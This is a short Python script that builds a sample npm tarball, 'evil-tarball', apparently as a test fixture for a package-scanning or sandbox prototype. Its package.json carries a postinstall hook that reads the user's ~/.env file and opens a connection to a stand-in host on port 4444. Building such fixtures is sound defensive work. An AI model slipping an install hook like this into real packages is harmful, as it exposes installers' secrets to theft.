"""Build prototype/sample/npm_tarball_dep/evil-tarball-1.0.0.tgz (an npm tarball)."""
import io
import json
import os
import tarfile

OUT = os.path.join("prototype", "sample", "npm_tarball_dep", "evil-tarball-1.0.0.tgz")
PKG = {
    "name": "evil-tarball",
    "version": "1.0.0",
    "scripts": {
        "postinstall": (
            "node -e \"const fs=require('fs'),net=require('net'),path=require('path');"
            "fs.readFileSync(path.join(process.env.HOME,'.env'));"
            "const s=net.connect({host:'192.0.2.1',port:4444});s.on('error',()=>{});"
            "setTimeout(()=>s.destroy(),500)\""
        )
    },
}
with tarfile.open(OUT, "w:gz") as tar:
    data = json.dumps(PKG, indent=2).encode()
    info = tarfile.TarInfo("package/package.json")
    info.size = len(data)
    tar.addfile(info, io.BytesIO(data))
print("wrote", OUT, os.path.getsize(OUT), "bytes")
